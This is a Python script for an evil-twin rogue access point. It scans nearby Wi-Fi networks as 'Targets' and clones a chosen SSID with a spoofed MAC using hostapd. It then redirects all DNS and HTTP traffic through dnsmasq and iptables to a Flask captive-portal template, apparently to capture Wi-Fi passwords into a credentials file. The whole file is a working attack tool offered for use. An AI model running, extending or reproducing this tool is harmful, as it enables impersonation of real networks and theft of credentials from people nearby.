from rich.console import Console
from rich.table import Table
from rich.panel import Panel
from rich import box
import os, subprocess, sys, time, tempfile, shutil, random
from multiprocessing import Process
from api import run_flask  

console = Console()

GATEWAY_IP = "192.168.50.1"
PORTAL_PORT = 80

TEMPLATES_PRECONFIG = {
    
    "Prueba": "templates_portal/Forms/Wifi/index.html"
}

CREDENTIALS_FILE = "credentials.txt"

# ---------------- Utils ----------------
def run_command(cmd):
    return subprocess.run(cmd, shell=True, capture_output=True, text=True).stdout

def write_file(path, content):
    with open(path, "w") as f:
        f.write(content.strip() + "\n")

def cleanup(interface):
    for cmd in [
        "pkill hostapd",
        "pkill dnsmasq",
        "iptables -F",
        "iptables -t nat -F",
        f"ip addr flush dev {interface}",
        f"ip link set {interface} down"
    ]:
        subprocess.run(cmd, shell=True, check=False)

def random_mac():
    return "02:%02x:%02x:%02x:%02x:%02x" % tuple(random.randint(0x00, 0x7f) for _ in range(5))

# ---------------- Selección de interface ----------------
def select_interface():
    console.print(Panel("Wi-Fi cards", style="bold red on white"))
    interfaces = run_command("iw dev | awk '$1==\"Interface\"{print $2}'").splitlines()
    for idx, iface in enumerate(interfaces, start=1):
        console.print(f"[red]{idx}[/] - [white]{iface}[/]")
    choice = console.input("\n[red]?[/] Select: ").strip()
    return interfaces[int(choice) - 1]

# ---------------- Selección de SSID ----------------
def select_target():
    console.print(Panel("Targets", style="bold red on white"))
    scan_output = run_command("iwlist scan")
    networks = []

    current_ssid, current_channel = None, None
    for line in scan_output.splitlines():
        line = line.strip()
        if line.startswith("Channel:"):
            current_channel = line.split(":")[1].strip()
        elif 'ESSID:' in line:
            current_ssid = line.split("ESSID:")[1].strip().strip('"')
            if current_ssid:
                networks.append((current_ssid, current_channel))

    table = Table(show_header=True, header_style="bold white", box=box.SIMPLE)
    table.add_column("#", style="bold red", justify="right")
    table.add_column("SSID", style="white")
    table.add_column("Channel", style="green", justify="center")

    for i, (ssid, channel) in enumerate(networks, start=1):
        table.add_row(str(i), ssid, channel if channel else "N/A")

    table.add_row(str(len(networks)+1), "[green]Enter manually[/green]", "-")
    console.print(table)

    choice = int(console.input("\n[red]?[/] Select: ")) - 1

    if choice == len(networks):
        ssid = console.input("[red]?[/] Enter SSID manually: ").strip()
        channel = console.input("[red]?[/] Enter channel (1-11, default random): ").strip()
        if not channel.isdigit() or not (1 <= int(channel) <= 11):
            channel = str(random.randint(1, 11))
    else:
        ssid = networks[choice][0]
        channel_input = console.input(f"[red]?[/] Enter channel manually (1-11) or Enter for random: ").strip()
        if channel_input.isdigit() and (1 <= int(channel_input) <= 11):
            channel = channel_input
        else:
            channel = str(random.randint(1, 11))

    mac = random_mac()
    psk = console.input("[red]?[/] WPA2 Password (Blank => Open Wi-Fi): ").strip()
    return ssid, psk, channel, mac

# ---------------- Selección de template ----------------
def select_preconfig():
    console.print(Panel("Templates", style="bold red on white"))
    options = list(TEMPLATES_PRECONFIG.keys())
    for idx, name in enumerate(options, start=1):
        console.print(f"[red]{idx}[/] - [white]{name}[/]")
    choice = int(console.input("\n[red]?[/] Select template: ")) - 1
    selected_name = options[choice]
    index_path = TEMPLATES_PRECONFIG[selected_name]
    base_folder = os.path.dirname(index_path)
    return base_folder, os.path.basename(index_path)

# ---------------- Función para inicializar Flask ----------------
def launch_flask(connections, template_folder, index_file):
    flask_process = Process(target=run_flask, args=(connections, template_folder, index_file), daemon=True)
    flask_process.start()
    console.print("[green]Flask portal started[/green]")
    return flask_process

# ---------------- Arranque del portal ----------------
def start_portal():
    iface = select_interface()
    ssid, psk, channel, mac = select_target()
    template_folder, index_file = select_preconfig()

    tempdir = tempfile.mkdtemp()
    hostapd_conf = os.path.join(tempdir, "hostapd.conf")
    dnsmasq_conf = os.path.join(tempdir, "dnsmasq.conf")

    try:
        cleanup(iface)
        run_command(f"nmcli dev set {iface} managed no")
        run_command(f"ip link set {iface} down")
        run_command(f"ip addr flush dev {iface}")
        run_command(f"ip link set {iface} address {mac}")
        run_command(f"ip addr add {GATEWAY_IP}/24 dev {iface}")
        run_command(f"ip link set {iface} up")
        time.sleep(1)

        # hostapd - Configuración base
        hostapd_config = f"""
interface={iface}
driver=nl80211
ssid={ssid}
hw_mode=g
channel={channel}
auth_algs=1
ignore_broadcast_ssid=0
"""
        # Añadir configuración WPA2 solo si se proporcionó una contraseña
        if psk:
            hostapd_config += f"""
wpa=2
wpa_passphrase={psk}
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP"""

        write_file(hostapd_conf, hostapd_config)

        # dnsmasq con redirección total
        write_file(dnsmasq_conf, f"""
interface={iface}
dhcp-range=192.168.50.10,192.168.50.100,12h
dhcp-option=3,{GATEWAY_IP}
dhcp-option=6,{GATEWAY_IP}
address=/#/{GATEWAY_IP}   
log-dhcp
        """)

        console.print("[yellow]Iniciando hostapd...[/yellow]")
        subprocess.Popen(["hostapd", hostapd_conf])
        time.sleep(2)

        console.print("[yellow]Iniciando dnsmasq...[/yellow]")
        subprocess.Popen(["dnsmasq", "-C", dnsmasq_conf, "--no-daemon"])

        run_command(f"iptables -t nat -A PREROUTING -i {iface} -p tcp --dport 80 -j DNAT --to {GATEWAY_IP}:{PORTAL_PORT}")
        run_command("iptables -t nat -A POSTROUTING -j MASQUERADE")
        run_command(f"iptables -A FORWARD -i {iface} -j ACCEPT")

        connections = set()
        launch_flask(connections, template_folder, index_file)

        while True:
            time.sleep(1)

    except KeyboardInterrupt:
        console.print("[white on red] Stopped by user [/]", highlight=False)
    finally:
        cleanup(iface)
        shutil.rmtree(tempdir)
        run_command(f"nmcli dev set {iface} managed yes")


if __name__ == "__main__":
    start_portal()
